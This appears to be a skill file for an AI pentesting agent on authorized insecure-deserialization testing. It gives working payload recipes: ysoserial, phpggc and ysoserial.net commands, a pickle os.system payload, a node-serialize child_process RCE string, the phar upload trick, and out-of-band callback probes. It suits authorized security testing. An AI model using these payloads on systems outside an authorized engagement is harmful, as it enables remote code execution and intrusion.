---
name: deserialization
description: "Invoke skill when the engagement authorizes testing insecure deserialization and object injection: Java (ysoserial, gadget chains, JRMP), PHP (PHPGGC, phar), Python pickle, .NET (ysoserial.net, ViewState), Node.js, Ruby Marshal, plus magic-method and POP-chain reasoning when no off-the-shelf chain fits."
---

# Deserialization Testing

Companion to `api-security` phase 5. Standing finding quality gates apply — a deserialization finding is only real once you show code execution or a concrete side effect, not just "the blob looks like Java serialization".

## Boundaries

- Gadget chains run commands; keep them to `id`/`whoami`/`hostname` unless the engagement allows more.
- Blind chains need an out-of-band callback (DNS or HTTP) you control. Record the exact callback in the evidence.
- Some chains are version-specific. Record the exact library versions you fingerprinted before claiming a chain applies.

## Phase 1: identify the format

| Signature | Format | Where it hides |
|---|---|---|
| `rO0AB` (base64) / `AC ED 00 05` (hex) | Java serialized | cookies, view state, RMI, JMX, `Content-Type: application/x-java-serialized-object` |
| `O:8:"stdClass"` | PHP serialize | cookies, cache entries, queue payloads, hidden form fields |
| `gASV` / `\x80\x04\x95` | Python pickle | ML model files, session stores, Celery |
| `AAEAAAD/////` | .NET BinaryFormatter | ViewState, cookies, remoting |
| `\x04\x08` | Ruby Marshal | Rails cookies (signed), cache |
| `{"_$$ND_FUNC$$_` | node-serialize | cookies, JSON bodies |

Also check: `phar://` (PHP deserializes phar metadata on any filesystem function), `__VIEWSTATE` (ASP.NET, needs the machine key), JWT with a serialized claim, and base64 blobs in cookies that decode to any of the above.

## Phase 2: Java

```bash
# fingerprint the chain first
java -jar ysoserial.jar URLDNS "http://CALLBACK/" > payload.bin
```

- `URLDNS` is the safe first probe: no dependencies, works on any JDK, proves deserialization with a DNS hit.
- Then try chains in order of likelihood for the fingerprinted libraries: CommonsCollections 3/4/5/6/7, CommonsBeanutils, Spring, Groovy, Hibernate, JDK7u21, JRMPClient.
- JRMP: `ysoserial JRMPListener` on your host, send `JRMPClient yourhost:port` — useful when the target cannot reach you over HTTP.
- Send as raw body, as a base64 cookie, or wrapped per the sink. Watch the callback.

## Phase 3: PHP

```bash
phpggc -l                       # list chains
phpggc Laravel/RCE1 system id -b   # base64
```

- Frameworks: Laravel, Symfony, Monolog, Guzzle, Doctrine, Slim, Yii, Magento, WordPress.
- `phar://` trick: upload a phar (disguised as jpg/zip), then trigger any filesystem function on `phar://path/to/file` — the metadata deserializes.
- PHP object injection without a known chain: look for `__destruct`, `__wakeup`, `__toString` in the codebase and build a POP chain by hand.

## Phase 4: Python, .NET, Node, Ruby

- **pickle**: `python3 -c 'import pickle,os;print(pickle.dumps(...))'` with a `__reduce__` returning `(os.system,("id",))`. Base64 it into the sink.
- **.NET**: `ysoserial.net -g TypeConfuseDelegate -f BinaryFormatter -c "cmd /c whoami" -o base64`. ViewState: `ysoserial.net -g ViewState -c ...` needs the `__VIEWSTATEGENERATOR` and machine key; try the default keys first. No mono or dotnet in the image — build the payload on a Windows host and copy the base64 in.
- **node-serialize**: `{"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('id',...)}()"}` — the trailing `()` is what makes it fire.
- **Ruby Marshal**: `Marshal.dump` a gadget from a known chain (Rails `ActiveSupport::Deprecation::DeprecatedInstanceVariableProxy`), base64 into the cookie.

## Phase 5: blind and side-effect-only

- No callback possible? Use a chain that writes a file you can then fetch, or one that sleeps (`Thread.sleep` in a Java chain) and measure the response time.
- A pure side effect (file write, cache poisoning) is still a finding if you can show the artifact.

## Tools

| Tool | Use | Notes |
|---|---|---|
| ysoserial | Java chains | jar, needs matching JDK |
| ysoserial.net | .NET chains | Windows-side; no mono or dotnet in the image, so build the payload on a Windows host and copy it in |
| phpggc | PHP chains | php |
| interactsh / webhook.site | out-of-band callback | external, verify reachability |

## Completion self-check

- [ ] format identified by signature, not guessed.
- [ ] library versions fingerprinted before naming a chain.
- [ ] callback or side-effect artifact captured.
- [ ] the exact chain and command recorded in the evidence.

---
## Worker checklist (every run)

- Restate the intent in one line and do only that; no opportunistic detours.
- One request per hypothesis; write raw output into the task directory before summarising it.
- Record each candidate as a fact with its evidence: sink, payload, callback hit, response body, captured file.
- Stop on the first environmental failure (missing tool, blocked egress, TLS/proxy) and hand off with one copy-pastable command.
- Respect pacing: 2 req/s per host, one request in flight, unless the scan format needs more.
- Before finishing: list what was tested, what was skipped, and why.
- Never claim a result you did not observe; quote the raw line.

## Penetration testing checklist

- Identify the format by signature across cookies, bodies, headers, and hidden fields.
- Check `phar://`, `__VIEWSTATE`, and serialized JWT claims.
- Fingerprint library versions before selecting a chain.
- Java: URLDNS first, then version-matched chains, JRMP when HTTP egress is blocked.
- PHP: phpggc by framework, phar upload trick, hand-built POP chain from magic methods.
- pickle, .NET, node-serialize, Ruby Marshal per format.
- Blind: file-write or sleep chain when no callback is possible.
- Prove impact end to end; a suspected pattern is not a finding until the request and response show the outcome.
- Record negative results too: "not vulnerable" with the tested payload is coverage.
